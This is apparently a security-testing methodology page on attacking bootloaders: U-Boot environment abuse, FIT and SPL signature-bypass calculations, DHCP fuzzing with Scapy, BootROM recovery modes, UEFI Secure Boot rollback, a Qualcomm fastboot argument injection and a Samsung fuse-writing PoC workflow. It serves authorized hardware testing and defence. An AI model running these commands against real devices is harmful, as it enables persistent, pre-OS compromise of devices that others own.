# Bootloader Testing

{{#include ../../banners/hacktricks-training.md}}

The following steps are recommended for modifying device startup configurations and testing bootloaders such as U-Boot and UEFI-class loaders. Focus on getting early code execution, assessing signature/rollback protections, and abusing recovery or network-boot paths.

Related: MediaTek secure-boot bypass via bl2_ext patching:

{{#ref}}
android-mediatek-secure-boot-bl2_ext-bypass-el3.md
{{#endref}}

## U-Boot quick wins and environment abuse

1. Access the interpreter shell
   - During boot, hit a known break key (often any key, 0, space, or a board-specific "magic" sequence) before `bootcmd` executes to drop to the U-Boot prompt.<sup>[[1]](#references)</sup>

2. Inspect boot state and variables
   - Useful commands:
     - `printenv` (dump environment)
     - `bdinfo` (board info, memory addresses)
     - `help bootm; help booti; help bootz` (supported kernel boot methods)
     - `help ext4load; help fatload; help tftpboot` (available loaders)

3. Modify boot arguments to get a root shell
   - Append `init=/bin/sh` so the kernel drops to a shell instead of normal init:
     ```
     # printenv
     # setenv bootargs 'console=ttyS0,115200 root=/dev/mtdblock3 rootfstype=<fstype> init=/bin/sh'
     # saveenv
     # boot    # or: run bootcmd
     ```

4. Netboot from your TFTP server
   - Configure network and fetch a kernel/fit image from LAN:
     ```
     # setenv ipaddr 192.168.2.2      # device IP
     # setenv serverip 192.168.2.1    # TFTP server IP
     # saveenv; reset
     # ping ${serverip}
     # tftpboot ${loadaddr} zImage           # kernel
     # tftpboot ${fdt_addr_r} devicetree.dtb # DTB
     # setenv bootargs "${bootargs} init=/bin/sh"
     # booti ${loadaddr} - ${fdt_addr_r}
     ```

5. Persist changes via environment
   - If env storage isn’t write-protected, you can persist control:
     ```
     # setenv bootcmd 'tftpboot ${loadaddr} fit.itb; bootm ${loadaddr}'
     # saveenv
     ```
   - Check for variables like `bootcount`, `bootlimit`, `altbootcmd`, `boot_targets` that influence fallback paths. Misconfigured values can grant repeated breaks into the shell.

6. Check debug/unsafe features
   - Look for: `bootdelay` > 0, `autoboot` disabled, unrestricted `usb start; fatload usb 0:1 ...`, ability to `loady`/`loads` via serial, `env import` from untrusted media, and kernels/ramdisks loaded without signature checks.

7. U-Boot image/verification testing
   - If the platform claims secure/verified boot with FIT images, try both unsigned and tampered images:
     ```
     # tftpboot ${loadaddr} fit-unsigned.itb; bootm ${loadaddr}     # should FAIL if FIT sig enforced
     # tftpboot ${loadaddr} fit-signed-badhash.itb; bootm ${loadaddr} # should FAIL
     # tftpboot ${loadaddr} fit-signed.itb; bootm ${loadaddr}        # should only boot if key trusted
     ```
   - Absence of `CONFIG_FIT_SIGNATURE`/`CONFIG_(SPL_)FIT_SIGNATURE` or legacy `verify=n` behavior often allows booting arbitrary payloads.
   - Don’t stop at a simple allow/deny result: recent FIT research showed that the verification path itself can be a pre-auth attack surface. Negative-test externally stored FIT data (`data-offset`, `data-position`, `data-size`), signed configuration selection, `loadables`, and overlay / `extra-conf` handling.
   - If you have a matching source tree, `test/vboot/vboot_test.sh` is a fast way to reproduce FIT verification behaviour in U-Boot sandbox before touching real hardware.<sup>[[10]](#references)</sup>

8. Standard Boot (`bootstd`), `extlinux`, and script bootflows
   - On modern U-Boot builds, `bootcmd` is often just a wrapper around Standard Boot. That means writable media, PXE, or SPI flash can become the real trust boundary even when the visible environment looks harmless.
   - `extlinux` bootmeth searches `extlinux/extlinux.conf` under `/` and `/boot`; the script bootmeth searches `boot.scr.uimg` first and then `boot.scr`. On network boot, the script filename can come from `boot_script_dhcp`.
   - Useful triage commands:
     ```
     # bootflow scan -l
     # bootflow list
     # bootflow select 0; bootflow info -d
     # bootmeth list
     # bootmeth order "extlinux script pxe"
     ```
   - Abuse cases to test: attacker-controlled USB/SD media earlier in `boot_targets`, writable `/boot/extlinux/extlinux.conf`, rogue TFTP supplying `boot.scr`, or SPI-backed script execution via `script_offset_f`.
   - If the platform relies on FIT verification, make sure configurations are signed at the configuration level and not only per-image; `required-mode=all` is stronger than accepting any single required key.

### SPL external FIT data copied before verification

For SPL FIT loading, an intact configuration signature does not make external payload metadata safe. U-Boot excludes `data-position`, `data-offset`, and `data-size` from signed configuration properties. In affected `load_simple_fit()` paths, SPL derives a source offset and copy length from those fields, then calls `info->read()` **before** checking the image hash. A crafted FIT on writable boot media can therefore overwrite RAM without forging a signature. The signed `load` property normally fixes the destination, so first determine whether an oversized copy can reach the stack or other control data from that address.<sup>[[15]](#references)[[16]](#references)</sup>

Trace the board's actual loader and memory map instead of assuming a flash read: the demonstrated RAM loader reached `spl_ram_load_read()` and `memcpy()`. At the call site, record `fit_offset` and any FIT base address added by the reader, the loader's block length (`spl_get_bl_len(info)`), any fork-specific alignment, the resulting `read_offset` and transfer `size`, destination `src_ptr`, and saved return-address location. Check whether a contiguous mapped source region covers the required copy distance, whether it overlaps the destination, and whether bytes at the source position can supply a pointer into attacker-controlled FIT data. The generic [partial return-address overwrite technique](../../binary-exploitation/stack-overflow/ret2win/) applies if a full pointer cannot satisfy the loader's alignment constraints.<sup>[[16]](#references)</sup>

In the researchers' 32-bit AST2600 test build, `src_ptr` was `0x80001000` and `memcpy`'s saved return address was at `0x902ffe24`. They used an upstream build modified with OpenBMC's stack placement and alignment helpers: the RAM reader added a `0x10000` FIT base, and those helpers rounded the source offset down to `ARCH_DMA_MINALIGN` (64 bytes). A useful little-endian pointer at `0x902fffe4` and a copy ending one byte short changed only the low three bytes of the saved return address, preserving its known zero high byte. The upstream RAM loader instead uses a block length of one byte, so this 64-byte alignment and partial-overwrite workaround are not general SPL requirements. Re-derive the addresses, loader block length, and copy extent for each build. In the original calculation below, `fit_offset` denotes the effective FIT-base addition by the RAM reader, not necessarily the argument passed to `load_simple_fit()`.<sup>[[16]](#references)</sup>

```text
distance      = saved_return_slot - destination = 0x102fee24
data-position = pointer_slot - distance - fit_offset = 0x7fff11c0
data-size     = distance + 3 = 0x102fee27
```

The upstream fix bounds both the raw `data-size` and the **block-aligned** transfer size before `info->read()`. Its overlay path passes the actual buffer capacity, while other callers use `CONFIG_SYS_BOOTM_LEN`, which is only a loose ceiling rather than proof that the destination has that much free memory. When assessing a vendor fork, verify those checks are present and compare the permitted copy range with the board's real SPL stack and reserved regions.<sup>[[15]](#references)[[16]](#references)</sup>

## Network-boot surface (DHCP/PXE) and rogue servers

9. PXE/DHCP parameter fuzzing
   - U-Boot’s legacy BOOTP/DHCP handling has had memory-safety issues. For example, CVE‑2024‑42040 describes memory disclosure via crafted DHCP responses that can leak bytes from U-Boot memory back on the wire.<sup>[[4]](#references)</sup> Exercise the DHCP/PXE code paths with overly long/edge-case values (option 67 bootfile-name, vendor options, file/servername fields) and observe for hangs/leaks.
   - Minimal Scapy snippet to stress boot parameters during netboot:
     ```python
     from scapy.all import *
     offer = (Ether(dst='ff:ff:ff:ff:ff:ff')/
              IP(src='192.168.2.1', dst='255.255.255.255')/
              UDP(sport=67, dport=68)/
              BOOTP(op=2, yiaddr='192.168.2.2', siaddr='192.168.2.1', chaddr=b'\xaa\xbb\xcc\xdd\xee\xff')/
              DHCP(options=[('message-type','offer'),
                            ('server_id','192.168.2.1'),
                            # Intentionally oversized and strange values
                            ('bootfile_name','A'*300),
                            ('vendor_class_id','B'*240),
                            'end']))
     sendp(offer, iface='eth0', loop=1, inter=0.2)
     ```
   - Also validate if PXE filename fields are passed to shell/loader logic without sanitization when chained to OS-side provisioning scripts.

10. Rogue DHCP server command injection testing
   - Set up a rogue DHCP/PXE service and try injecting characters into filename or options fields to reach command interpreters in later stages of the boot chain. Metasploit’s DHCP auxiliary, `dnsmasq`, or custom Scapy scripts work well. Ensure you isolate the lab network first.

## SoC ROM recovery modes that override normal boot

Many SoCs expose a BootROM "loader" mode that will accept code over USB/UART even when flash images are invalid. If secure-boot fuses aren’t blown, this can provide arbitrary code execution very early in the chain.

- NXP i.MX (Serial Download Mode)
  - Tools: `uuu` (mfgtools3) or `imx-usb-loader`.
  - Example: `imx-usb-loader u-boot.imx` to push and run a custom U-Boot from RAM.
- Allwinner (FEL)
  - Tool: `sunxi-fel`.
  - Example: `sunxi-fel -v uboot u-boot-sunxi-with-spl.bin` or `sunxi-fel write 0x4A000000 u-boot-sunxi-with-spl.bin; sunxi-fel exe 0x4A000000`.
- Rockchip (MaskROM)
  - Tool: `rkdeveloptool`.
  - Example: `rkdeveloptool db loader.bin; rkdeveloptool ul u-boot.bin` to stage a loader and upload a custom U-Boot.

Assess whether the device has secure-boot eFuses/OTP burned. If not, BootROM download modes frequently bypass any higher-level verification (U-Boot, kernel, rootfs) by executing your first-stage payload directly from SRAM/DRAM.

## UEFI/PC-class bootloaders: quick checks

11. ESP tampering, rollback, and key-enrollment testing
   - Mount the EFI System Partition (ESP) and check for loader components: `EFI/Microsoft/Boot/bootmgfw.efi`, `EFI/BOOT/BOOTX64.efi`, `EFI/ubuntu/shimx64.efi`, `grubx64.efi`, vendor logo paths.
   - Dump Secure Boot state and key databases from the OS when possible:
     ```bash
     mokutil --sb-state
     efi-readvar -v PK
     efi-readvar -v KEK
     efi-readvar -v db
     efi-readvar -v dbx
     ```
   - If the platform is in Setup Mode, accepts unauthenticated key enrollment, or ships with a test/default Platform Key (PKfail class), a local admin or physical attacker can enroll their own KEK/db and keep Secure Boot looking “enabled” while booting arbitrary EFI binaries.<sup>[[3]](#references)</sup>
   - Try booting with downgraded or known-vulnerable signed boot components if Secure Boot revocations (dbx) aren’t current. If the platform still trusts old shims/bootmanagers, you can often load your own kernel or `grub.cfg` from the ESP to gain persistence.
   - On Windows, patched hosts can still accept vulnerable signed boot managers if the `Microsoft Windows Production PCA 2011` signer remains absent from firmware `dbx`, as observed with BlackX.<sup>[[13]](#references)[[14]](#references)</sup> A Baton Drop-style bypass can enroll an attacker MOK; a legitimate shim can then load an EFI payload signed by that key on later boots.<sup>[[12]](#references)[[13]](#references)</sup> Revoking the old Windows signer later does not remove the enrolled MOK, so the shim-based path can persist if that shim remains trusted.<sup>[[12]](#references)</sup>
   - Before testing this rollback path on an authorized UEFI machine, check the **effective firmware revocation state**, not just the Windows update history.<sup>[[13]](#references)[[14]](#references)</sup> Microsoft gives this read-only elevated PowerShell check for the 2011 signer in `dbx`:<sup>[[14]](#references)</sup>
     ```powershell
     [System.Text.Encoding]::ASCII.GetString((Get-SecureBootUEFI dbx).Bytes) -match 'Microsoft Windows Production PCA 2011'
     ```
     `False` is only a lead: confirm the specific signed boot component and other revocations in a recoverable lab.<sup>[[12]](#references)[[14]](#references)</sup> A pending registry update or an expired signing certificate is not equivalent to a completed `dbx` revocation.<sup>[[13]](#references)[[14]](#references)</sup>

12. Stale shim / SBAT / dbx revocation testing
   - Old Microsoft-signed shims and vendor forks can still act as a BYOVD-style bootkit path if revocations are stale. In an isolated lab, place a historically vulnerable shim on the ESP and attempt to chainload your own `grubx64.efi` or kernel.<sup>[[11]](#references)</sup>
   - Quick triage:
     ```bash
     sbverify --list shimx64.efi
     objdump -s -j .sbat shimx64.efi | less
     efibootmgr -v
     ```
   - If the shim still runs despite being on the revocation list, the firmware/OS has stale `dbx` updates or trusts a forked loader that never inherited upstream SBAT protections.

13. Boot logo parsing bugs (LogoFAIL class)
   - Several OEM/IBV firmwares were vulnerable to image-parsing flaws in DXE that process boot logos. If an attacker can place a crafted image on the ESP under a vendor-specific path (e.g., `\EFI\<vendor>\logo\*.bmp`) and reboot, code execution during early boot may be possible even with Secure Boot enabled. Test whether the platform accepts user-supplied logos and whether those paths are writable from the OS.<sup>[[2]](#references)</sup>


## Android/Qualcomm ABL + GBL (Android 16) trust gaps

On Android 16 devices that use Qualcomm's ABL to load the **Generic Bootloader Library (GBL)**, validate whether ABL **authenticates** the UEFI app it loads from the `efisp` partition. If ABL only checks for a UEFI app **presence** and does not verify signatures, a write primitive to `efisp` becomes **pre-OS unsigned code execution** at boot.<sup>[[6]](#references)[[7]](#references)</sup>

Practical checks and abuse paths:

- **efisp write primitive**: You need a way to write a custom UEFI app into `efisp` (root/privileged service, OEM app bug, recovery/fastboot path). Without this, the GBL loading gap is not directly reachable.<sup>[[6]](#references)</sup>
- **fastboot OEM argument injection** (ABL bug): Some builds accept extra tokens in `fastboot oem set-gpu-preemption` and append them to the kernel cmdline. This can be used to force permissive SELinux, enabling protected partition writes:
  ```bash
  fastboot oem set-gpu-preemption 0 androidboot.selinux=permissive
  ```
  If the device is patched, the command should reject extra arguments.<sup>[[5]](#references)[[6]](#references)</sup>
- **Bootloader unlock via persistent flags**: A boot-stage payload can flip persistent unlock flags (e.g., `is_unlocked=1`, `is_unlocked_critical=1`) to emulate `fastboot oem unlock` without OEM server/approval gates. This is a durable posture change after the next reboot.<sup>[[6]](#references)</sup>

Defensive/triage notes:

- Confirm whether ABL performs signature verification on the GBL/UEFI payload from `efisp`. If not, treat `efisp` as a high‑risk persistence surface.
- Track whether ABL fastboot OEM handlers are patched to **validate argument counts** and reject additional tokens.<sup>[[8]](#references)[[9]](#references)</sup>

## Samsung S-LK compressed-download callback overwrite and KEY2 fusing

The S-LK PoC implements this local USB path for Exynos `s5e8825` and `s5e9925`; a model name alone is not enough to establish compatibility.<sup>[[17]](#references)</sup> It stages a loader through the Odin download protocol, advances the compressed-download output until the USB response callback is reachable, and replaces that callback with a pointer into staged code.<sup>[[19]](#references)</sup> Its resolver derives the callback, buffer layout, block-I/O routines and executable mapping from the supplied LK image and rejects unexpected layouts, but it cannot confirm that the device runs that same image.<sup>[[18]](#references)</sup> Unlike an unfused BootROM download path, this approach first obtains code execution inside the running bootloader and then changes its trust state.<sup>[[19]](#references)[[21]](#references)</sup>

Use a matching stock bootloader archive and device PIT, with the signing material expected by `sign_bl.py`.<sup>[[20]](#references)</sup> The signer checks the BL/PIT product identity and partition sizes before writing re-signed outputs.<sup>[[20]](#references)</sup> Build the repository's Rust Android resigner with Cargo before using the signing workflow.<sup>[[17]](#references)</sup> The build script invokes the offset resolver and packages the bootloader and PIT for its loader; do not reuse offsets or a bundle from another build.<sup>[[22]](#references)</sup> With libusb access to the phone in Odin mode, the documented workflow is:<sup>[[17]](#references)</sup>

```bash
python3 -m pip install -r requirements.txt
./sign_bl.py --soc s5e8825 BL.tar.md5 device.pit
./build_loader.sh --soc s5e8825 BL_RESIGNED.tar.md5 device_RESIGNED.pit
./flash_and_fuse.py --soc s5e8825
```

The loader validates the bundle and PIT mappings, calls the OTP service to write and activate Secure Boot KEY2, then flashes the bootloader images and PIT through LK block-I/O routines with read-back hash checks.<sup>[[21]](#references)</sup> **The fuse operation precedes flashing**: a later flash error can leave the trust state changed without a complete matching image set.<sup>[[21]](#references)</sup> Treat this as a recoverability-sensitive boot-chain operation, not a general-purpose unlock for other Samsung platforms.<sup>[[17]](#references)[[21]](#references)</sup>

## Hardware caution

Be cautious when interacting with SPI/NAND flash during early boot (e.g., grounding pins to bypass reads) and always consult the flash datasheet. Mistimed shorts can corrupt the device or the programmer.

## Notes and additional tips

- Try `env export -t ${loadaddr}` and `env import -t ${loadaddr}` to move environment blobs between RAM and storage; some platforms allow importing env from removable media without authentication.
- For persistence on Linux-based systems that boot via `extlinux.conf`, modifying the `APPEND` line (to inject `init=/bin/sh` or `rd.break`) on the boot partition is often enough when no signature checks are enforced.
- If the target uses dual-slot / A/B updates, review the anti-rollback and slot-desync techniques in the [firmware analysis overview](README.md) so you don’t miss updater-only trust gaps outside the bootloader itself.
- If userland provides `fw_printenv/fw_setenv`, validate that `/etc/fw_env.config` matches the real env storage. Misconfigured offsets let you read/write the wrong MTD region.

## References

- [1] [Firmware Security Testing Methodology](https://scriptingxss.gitbook.io/firmware-security-testing-methodology/)
- [2] [Finding LogoFAIL: The dangers of image parsing during system boot](https://www.binarly.io/blog/finding-logofail-the-dangers-of-image-parsing-during-system-boot)
- [3] [PKfail: Untrusted Platform Keys Undermine Secure Boot on UEFI Ecosystem](https://www.binarly.io/blog/pkfail-untrusted-platform-keys-undermine-secure-boot-on-uefi-ecosystem)
- [4] [CVE-2024-42040 Detail](https://nvd.nist.gov/vuln/detail/CVE-2024-42040)
- [5] [Preempted: Unlocking Xiaomi via two unsanitized strings](https://bestwing.me/preempted-unlocking-xiaomi-via-two-unsanitized-strings.html)
- [6] [Qualcomm Snapdragon 8 Elite GBL exploit lets attackers unlock bootloaders](https://www.androidauthority.com/qualcomm-snapdragon-8-elite-gbl-exploit-bootloader-unlock-3648651/)
- [7] [Generic Bootloader (GBL) architecture](https://source.android.com/docs/core/architecture/bootloader/generic-bootloader)
- [8] [QcomModulePkg: Fix propagation of untrusted input into kernel cmdline](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/f09c2fe3d6c42660587460e31be50c18c8c777ab)
- [9] [QcomModulePkg: add check for set-hw-fence-value command](https://git.codelinaro.org/clo/la/abl/tianocore/edk2/-/commit/78297e8cfe091fc59c42fc33d3490e2008910fe2)
- [10] [Unfit to boot: breaking U-Boot's FIT signature verification](https://www.binarly.io/blog/unfit-to-boot-breaking-u-boots-fit-signature-verification)
- [11] [Vulnerability Note VU#616257 - Microsoft-signed UEFI shim bootloaders vulnerable to Secure Boot bypass](https://kb.cert.org/vuls/id/616257)
- [12] [BlackLotus UEFI bootkit: Myth confirmed](https://www.welivesecurity.com/2023/03/01/blacklotus-uefi-bootkit-myth-confirmed/)
- [13] [BlackX: a BlackLotus-like UEFI bootkit](https://securelist.com/uefi-bootkit-blackx/121539/)
- [14] [How to manage Windows Boot Manager revocations for Secure Boot changes](https://support.microsoft.com/en-us/servicing/os/windows/2023/03/how-to-manage-the-windows-boot-manager-revocations-for-secure-boot-changes-associated-with-cve-2023)
- [15] [U-Boot patch: bound the external data size before reading it](https://github.com/u-boot/u-boot/commit/8f71d7170f5c3abadee45683e35ae6d925b6d417)
- [16] [Hidden beneFITs: Bypassing Signature Verification in U-Boot SPL](https://www.binarly.io/blog/signature-verification-bypass-in-u-boot-spl)
- [17] [SVE-2026-3546: Unsigned code loading for S-LK](https://github.com/Gabriel2392/SVE-2026-3546)
- [18] [S-LK platform offset resolver](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/resolve.py)
- [19] [S-LK Odin loader and fuse driver](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/flash_and_fuse.py)
- [20] [S-LK bootloader and PIT signing workflow](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/sign_bl.py)
- [21] [S-LK loader payload](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/loader/payload.c)
- [22] [S-LK loader build script](https://github.com/Gabriel2392/SVE-2026-3546/blob/master/build_loader.sh)
